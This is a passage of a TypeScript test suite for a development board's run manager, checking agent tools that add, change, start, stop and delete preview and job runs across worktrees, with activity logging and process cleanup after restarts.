  it('adds a run with the REST defaults, changes and deletes any run, the human’s too, each in the activity', async () => {
    useFake()
    const repo = addRepo('agent-made')
    const human = run(repo, { name: 'Web', env: { API_URL: 'x' } })
    const added = await tool('add_run', {
      repoId: repo.id,
      name: 'Worker',
      type: 'job',
      start: 'python w.py',
    })
    expect(added.error).toBe(false)
    const worker = JSON.parse(added.text)
    expect(worker).toMatchObject({
      repoId: repo.id,
      name: 'Worker',
      type: 'job',
      start: 'python w.py',
      port: null,
      healthPath: '',
      position: 1,
      createdBy: 'claude',
    })
    const site = JSON.parse(
      (await tool('add_run', { repoId: repo.id, name: 'Site', type: 'preview', start: 'node site.js' })).text,
    )
    expect(site).toMatchObject({ port: null, healthPath: '/', position: 2, createdBy: 'claude' })
    expect(agentRuns(repo.id).map((r) => [r.name, r.createdBy])).toEqual([
      ['Web', 'enrique'],
      ['Worker', 'claude'],
      ['Site', 'claude'],
    ])

    // The human's run: what it runs changes, the rest stays; a change of type takes that type's own port.
    const changed = await tool('update_run', {
      runId: human.id,
      start: 'node server.js --agent',
      port: 47160,
    })
    expect(changed.error).toBe(false)
    expect(JSON.parse(changed.text)).toMatchObject({
      id: human.id,
      start: 'node server.js --agent',
      port: 47160,
      env: { API_URL: 'x' },
      createdBy: 'enrique',
    })
    expect(rc.getRunConfig(human.id)).toMatchObject({ start: 'node server.js --agent', port: 47160 })
    const toJob = JSON.parse(
      (await tool('update_run', { runId: human.id, type: 'job', name: 'Web job' })).text,
    )
    expect(toJob).toMatchObject({
      type: 'job',
      name: 'Web job',
      port: null,
      healthPath: '',
      env: { API_URL: 'x' },
    })
    expect(rc.getRunConfig(human.id)).toMatchObject({ type: 'job', port: null, healthPath: '' })

    const deleted = await tool('delete_run', { runId: human.id })
    expect(deleted.error).toBe(false)
    expect(JSON.parse(deleted.text)).toMatchObject({ id: human.id, name: 'Web job' })
    expect(agentRuns(repo.id).map((r) => r.name)).toEqual(['Worker', 'Site'])

    expect(activityOf(repo.id).filter((a) => a.actor === 'claude')).toEqual(
      [
        `added the job run Worker to repo ${repo.name}`,
        `added the preview run Site to repo ${repo.name}`,
        `changed the run Web of repo ${repo.name}`,
        `changed the run Web (now Web job) of repo ${repo.name}`,
        `removed the run Web job from repo ${repo.name}`,
      ].map((text) => ({ projectId, actor: 'claude', kind: 'project', text })),
    )
  })

  it('refuses what REST refuses, with the field, and stores nothing; an unknown repo or run is not found', async () => {
    const repo = addRepo('agent-checked')
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const before = agentRuns(repo.id)
    const add = (over: Record<string, unknown>) =>
      tool('add_run', { repoId: repo.id, name: 'Web', type: 'preview', start: 'node s.js', ...over })
    const bad: [() => Promise<{ error: boolean; text: string }>, string][] = [
      [() => add({ name: '' }), 'name: give the run a name'],
      [() => add({ name: 'WORKER' }), 'name: the repo already has a run named Worker'],
      [() => add({ type: 'cron' }), 'type: preview or job'],
      [() => add({ start: '  ' }), 'start: give the command that starts it'],
      [() => add({ env: { 'NOT OK': '1' } }), 'env: NOT OK is not a variable name (letters, digits, _)'],
      [() => add({ env: { PORT: '3000' } }), 'env: PORT is set by the board itself'],
      [() => add({ port: 47100 }), 'port: auto, or a port from 47101 to 47199'],
      [() => add({ port: 47200 }), 'port: auto, or a port from 47101 to 47199'],
      [() => add({ healthPath: 'up' }), 'healthPath: a path starting with /'],
      [() => add({ type: 'job', port: 47120 }), 'port: a job has no port'],
      [() => add({ type: 'job', healthPath: '/' }), 'healthPath: a job has no health path'],
      [() => tool('update_run', { runId: worker.id, port: 47150 }), 'port: a job has no port'],
      [() => tool('update_run', { runId: worker.id, name: '' }), 'name: give the run a name'],
      [() => tool('add_run', { repoId: 999_999, name: 'X', type: 'job', start: 'x' }), 'repo not found'],
      [() => tool('update_run', { runId: 999_999, start: 'x' }), 'run not found'],
      [() => tool('delete_run', { runId: 999_999 }), 'run not found'],
    ]
    for (const [send, message] of bad) expect(await send()).toEqual({ error: true, text: message })
    expect(agentRuns(repo.id)).toEqual(before)
  })

  it('a run an agent adds lists and starts like the human’s, and delete_run stops it first', async () => {
    useFake()
    const repo = addRepo('agent-runs')
    const { t, ws, dir } = ticketIn(repo)
    const made = await tool('add_run', {
      repoId: repo.id,
      name: 'Api',
      type: 'preview',
      build: 'npm run build',
      start: 'npm start',
      env: { MODE: 'agent' },
      port: 47170,
    })
    const api = JSON.parse(made.text)
    const listed = JSON.parse((await tool('list_runs', { ticketId: t.id })).text)
    expect(listed.repos[0].runs).toMatchObject([{ id: api.id, name: 'Api', start: 'npm start', port: 47170 }])
    const started = await tool('start_run', { ticketId: t.id, run: 'api' })
    expect(JSON.parse(started.text)).toMatchObject({ status: 'building', runId: api.id })
    await vi.waitFor(() => expect(status(ws.id, api.id)).toBe('running'))
    const inWorktree = fake.calls.filter((c) => c.cwd === dir)
    expect(inWorktree.map((c) => [c.command, c.shell])).toEqual([
      ['npm run build', true],
      ['npm start', true],
    ])
    const server = inWorktree.at(-1)!
    expect(server.env).toMatchObject({ MODE: 'agent', PORT: '47170' })
    expect(state(ws.id, api.id)!.port).toBe(47170)

    expect((await tool('delete_run', { runId: api.id })).error).toBe(false)
    await vi.waitFor(() => expect(state(ws.id, api.id)).toBeNull())
    expect(fake.killed).toContain(server.pid)
    expect(agentRuns(repo.id)).toEqual([])
    const stopped = dbm.db
      .select()
      .from(dbm.schema.activity)
      .where(eq(dbm.schema.activity.refId, t.id))
      .all()
      .map((a) => a.text)
    expect(stopped).toContainEqual(
      expect.stringMatching(/^stopped the preview \(its run was removed from the settings\)/),
    )
  })
})

// Last: this loads the module afresh, as a restarted board would.
describe('one run going from two worktrees of a repo of the ticket', () => {
  async function twice(tag: string) {
    const repo = addRepo(`twice-${tag}`)
    const web = run(repo, { name: 'Web' })
    const { t, ws } = ticketIn(repo, { branch: 'feat' })
    const ws2 = features.addWorkspace(t.id, { name: 'wt2', branch: 'other', path: worktree(repo) }, 'claude')
    for (const w of [ws, ws2]) {
      const started = await call('POST', `/api/workspaces/${w.id}/runs/${web.id}/start`, {}, 'agent')
      expect(started.status).toBe(202)
      await vi.waitFor(() => expect(status(w.id, web.id)).toBe('running'))
    }
    const listed = (await (await call('GET', `/api/tickets/${t.id}/runs`)).json()) as TicketRunsView
    const row = listed.repos[0]!.runs[0]!
    const other = row.workspaceId === ws.id ? ws2 : ws
    return { repo, web, t, ws, ws2, listed, row, other }
  }
  type TicketRunsView = import('./ticketRuns').TicketRuns

  it('lists the one its row does not show under alsoRunning, with its workspace and link', async () => {
    useFake()
    const r = await twice('list')
    expect(r.row.state?.status).toBe('running')
    expect(r.listed.orphaned).toEqual([])
    expect(
      r.listed.alsoRunning.map((o) => [o.repoId, o.runId, o.name, o.workspace.id, o.state.status]),
    ).toEqual([[r.repo.id, r.web.id, 'Web', r.other.id, 'running']])
    const also = r.listed.alsoRunning[0]!
    expect(also.state.url).toBe(state(r.other.id, r.web.id)!.url)
    expect(also.reason).toBe(
      `Web of ${r.repo.name} also goes from workspace ${r.other.name}; its row shows workspace ${r.row.workspaceId === r.ws.id ? r.ws.name : r.ws2.name}`,
    )
    // list_runs says the same.
    const viaMcp = JSON.parse((await tool('list_runs', { ticketId: r.t.id })).text) as TicketRunsView
    expect(viaMcp.alsoRunning.map((o) => o.workspace.id)).toEqual([r.other.id])
  })

  it('stop_run by name stops it from both worktrees', async () => {
    useFake()
    const r = await twice('name')
    const stopped = await tool('stop_run', { ticketId: r.t.id, run: 'web' })
    expect(stopped.error).toBe(false)
    // The answer is the run its row shows.
    expect(JSON.parse(stopped.text)).toMatchObject({
      status: 'stopped',
      workspaceId: r.row.workspaceId,
      runId: r.web.id,
    })
    expect([status(r.ws.id, r.web.id), status(r.ws2.id, r.web.id)]).toEqual(['stopped', 'stopped'])
    const after = (await (await call('GET', `/api/tickets/${r.t.id}/runs`)).json()) as TicketRunsView
    expect(after.alsoRunning).toEqual([])
    expect(runs.activeRuns()).toEqual([])
  })

  it('Stop all stops both', async () => {
    useFake()
    const r = await twice('all')
    const stopped = await call('POST', `/api/tickets/${r.t.id}/runs/stop`, {}, 'agent')
    expect(stopped.status).toBe(200)
    const { results } = (await stopped.json()) as { results: { workspaceId: number; ok: boolean }[] }
    expect(results.map((x) => [x.workspaceId, x.ok]).sort()).toEqual(
      [
        [r.ws.id, true],
        [r.ws2.id, true],
      ].sort(),
    )
    expect(runs.activeRuns()).toEqual([])
  })
})

describe('after a restart', () => {
  it('a preview remembered from before runs were configurable is its default run’s, stopped', async () => {
    const repo = addRepo('agent-board-legacy')
    fs.writeFileSync(path.join(repo.main, 'package.json'), JSON.stringify({ name: 'agent-board' }))
    const { ws, dir } = ticketIn(repo)
    // previews.json as the board wrote it before: one entry per workspace, no run.
    const file = path.join(process.env.DATA_DIR!, 'previews.json')
    const legacy = {
      workspaceId: ws.id,
      ticketId: ws.ticketId,
      status: 'running',
      step: null,
      port: 47123,
      pid: 4242,
      url: 'http://127.0.0.1:47123',
      startedAt: '2026-10-20T10:00:00.000Z',
      runningAt: '2026-10-20T10:01:00.000Z',
      stoppedAt: null,
      reason: null,
      tail: [],
      tailLog: null,
      path: dir,
      logs: {
        build: path.join(dir, 'data', 'preview', 'logs', 'build.log'),
        server: path.join(dir, 'data', 'preview', 'logs', 'server.log'),
      },
      dataDir: path.join(dir, 'data', 'preview'),
    }
    fs.writeFileSync(file, JSON.stringify([legacy]))
    features.setWorkspacePreview(ws.id, legacy.url, 'board')

    delete (globalThis as Record<symbol, unknown>)[runs.KEPT]
    vi.resetModules()
    const fresh = await import('./runs')
    const after = new FakeRunner()
    fresh.setPreviewRunner(after)
    const mp = await import('./managedPreview')
    const preview = mp.previewRunOf(ws.id)!
    expect(preview).toMatchObject({ name: 'Preview', type: 'preview' })
    expect(fresh.runState(ws.id, preview.id)).toMatchObject({
      status: 'stopped',
      reason: 'stopped when the board restarted',
      runName: 'Preview',
      url: null,
      port: null,
    })
    expect(mp.managedPreview(ws.id)).toMatchObject({ status: 'stopped', reason: mp.RESTARTED })
    expect(wsRow(ws.id).previewUrl).toBe('')
    expect(after.calls).toEqual([])
  })

  it('a job and a build left running when the board went down are ended by the next board', async () => {
    runs.setPreviewRunner(null)
    const repo = addRepo('agent-board-orphans')
    const job = run(repo, { name: 'Worker', type: 'job', start: 'sleep 1000', healthPath: '' })
    const slow = run(repo, {
      name: 'Slow',
      type: 'job',
      build: 'sleep 1001',
      start: 'sleep 1002',
      healthPath: '',
    })
    const { ws } = ticketIn(repo)
    runs.startRun(ws.id, job.id, 'claude')
    runs.startRun(ws.id, slow.id, 'claude')
    await vi.waitFor(() => expect(status(ws.id, job.id)).toBe('running'), { timeout: 60_000 })
    await vi.waitFor(() => expect(status(ws.id, slow.id)).toBe('building'), { timeout: 60_000 })
    await vi.waitFor(() => expect(state(ws.id, slow.id)?.pid).toEqual(expect.any(Number)), {
      timeout: 60_000,
    })
    const pids = [state(ws.id, job.id)!.pid!, state(ws.id, slow.id)!.pid!]
    const alive = (pid: number) => {
      try {
        process.kill(pid, 0)
        return true
      } catch {
        return false
      }
    }
    expect(pids.map(alive)).toEqual([true, true])

    // The board goes down without its exit hooks (under `vite dev` they never run), the runs keep going.
    delete (globalThis as Record<symbol, unknown>)[runs.KEPT]
    vi.resetModules()
    const fresh = await import('./runs')
    expect(fresh.runState(ws.id, job.id)).toMatchObject({ status: 'stopped', reason: runs.RESTARTED })
    expect(fresh.runState(ws.id, slow.id)).toMatchObject({ status: 'stopped', reason: runs.RESTARTED })
    // Killed, then reaped by this process: a zombie still answers to a signal 0 until it is.
    await vi.waitFor(() => expect(pids.map(alive)).toEqual([false, false]), { timeout: 10_000 })
  })

  it('runs the vite process ends as the board goes down are stopped, not failed, while the worker sees them exit', async () => {
    /** Real processes, so their exits come from the system; ports and answers stay the fake's. */
    class RealProcesses extends FakeRunner {
      spawn(command: string, _args: string[], opts: { cwd: string; env: NodeJS.ProcessEnv; log: string }) {
        const child = spawn(command, { cwd: opts.cwd, shell: true, detached: true, stdio: 'ignore' })
        const exited = new Promise<number | null>((resolve) => child.once('exit', resolve))
        return { pid: child.pid, exited }
      }
      killTreeSync(pid: number) {
        killProcessTreeSync(pid)
      }
    }
    const { endRunsLeftBehind, killProcessTreeSync } = await import('./runsLeftBehind')
    const real = new RealProcesses()
    runs.setPreviewRunner(real)
    const repo = addRepo('agent-board-going-down')
    const web = run(repo, { name: 'Web', start: 'sleep 1000' })
    const job = run(repo, { name: 'Worker', type: 'job', start: 'sleep 1000', healthPath: '' })
    const slow = run(repo, { name: 'Slow', type: 'job', build: 'sleep 1001', start: 'true', healthPath: '' })
    const crash = run(repo, { name: 'Crash', type: 'job', start: 'sleep 1000', healthPath: '' })
    const { t, ws } = ticketIn(repo)
    setLimit(10)
    for (const r of [web, job, slow, crash]) runs.startRun(ws.id, r.id, 'claude')
    await vi.waitFor(() => expect(state(ws.id, web.id)?.port).toEqual(expect.any(Number)), {
      timeout: 60_000,
    })
    real.up.add(`http://127.0.0.1:${state(ws.id, web.id)!.port}`)
    await vi.waitFor(
      () => {
        for (const r of [web, job, crash]) expect(status(ws.id, r.id)).toBe('running')
        expect(state(ws.id, slow.id)).toMatchObject({ status: 'building', pid: expect.any(Number) })
      },
      { timeout: 60_000 },
    )

    // A run that ends by itself, by the same signal, is still a failure.
    killProcessTreeSync(state(ws.id, crash.id)!.pid!)
    await vi.waitFor(() => expect(status(ws.id, crash.id)).toBe('failed'), { timeout: 10_000 })

    // What the vite process does on SIGTERM and again on its exit, this worker still alive.
    const file = path.join(process.env.DATA_DIR!, 'previews.json')
    endRunsLeftBehind(file)
    endRunsLeftBehind(file)
    await vi.waitFor(() => expect(runs.activeRuns()).toEqual([]), { timeout: 10_000 })

    const saved = JSON.parse(fs.readFileSync(file, 'utf8')) as { runId: number }[]
    for (const r of [web, job, slow])
      expect(saved.find((e) => e.runId === r.id)).toMatchObject({
        status: 'stopped',
        reason: runs.RESTARTED,
        pid: null,
        url: null,
      })
    expect(wsRow(ws.id).previewUrl).toBe('')
    const notes = dbm.db
      .select()
      .from(dbm.schema.ticketEvents)
      .where(eq(dbm.schema.ticketEvents.ticketId, t.id))
      .all()
      .map((e) => e.note)
    expect(notes.filter((note) => note.includes('failed'))).toEqual([])
  }, 90_000)

  it('does not end a remembered process id that may belong to another program by now', async () => {
    const other = spawn('sleep', ['1000'], { detached: true, stdio: 'ignore' })
    other.unref()
    try {
      const repo = addRepo('agent-board-reused')
      const job = run(repo, { name: 'Worker', type: 'job', start: 'sleep 1000', healthPath: '' })
      const { ws, dir } = ticketIn(repo)
      // An entry as the board wrote it before it kept the process's start time: its pid is not its run's.
      const file = path.join(process.env.DATA_DIR!, 'previews.json')
      const stale = {
        workspaceId: ws.id,
        ticketId: ws.ticketId,
        runId: job.id,
        runName: job.name,
        runType: 'job',
        repoId: repo.id,
        previewBase: null,
        status: 'running',
        step: null,
        port: null,
        pid: other.pid,
        url: null,
        startedAt: '2026-10-20T10:00:00.000Z',
        runningAt: '2026-10-20T10:01:00.000Z',
        stoppedAt: null,
        reason: null,
        tail: [],
        tailLog: null,
        path: dir,
        logs: {
          build: path.join(dir, 'data', 'preview', 'logs', 'build.log'),
          server: path.join(dir, 'data', 'preview', 'logs', 'server.log'),
        },
        dataDir: path.join(dir, 'data', 'preview'),
      }
      fs.writeFileSync(file, JSON.stringify([stale]))

      delete (globalThis as Record<symbol, unknown>)[runs.KEPT]
      vi.resetModules()
      const fresh = await import('./runs')
      expect(fresh.runState(ws.id, job.id)).toMatchObject({ status: 'stopped', reason: runs.RESTARTED })
      expect(() => process.kill(other.pid!, 0)).not.toThrow()
    } finally {
      other.kill('SIGKILL')
    }
  })
})

describe('on the work timeline', () => {
  it("records a preview run's states under its name, and nothing of a job", async () => {
    useFake()
    const repo = addRepo('timeline')
    const web = run(repo, { name: 'Web' })
    const worker = run(repo, { name: 'Worker', type: 'job', start: 'python w.py', healthPath: '' })
    const { t, ws } = ticketIn(repo)
    const s = await running(ws.id, web.id)
    await running(ws.id, worker.id)
    await runs.stopRun(ws.id, web.id, 'stopped by claude', 'claude')
    await runs.stopRun(ws.id, worker.id, 'stopped by claude', 'claude')
    const notes = dbm.db
      .select()
      .from(dbm.schema.ticketEvents)
      .where(eq(dbm.schema.ticketEvents.ticketId, t.id))
      .all()
      .filter((e) => e.kind === 'preview')
      .map((e) => [e.note, e.agent])
    expect(notes).toEqual([
      ['Web building', 'board'],
      [`Web running ${s.url}`, 'board'],
      ['Web stopped: stopped by claude', 'board'],
    ])
  })
})
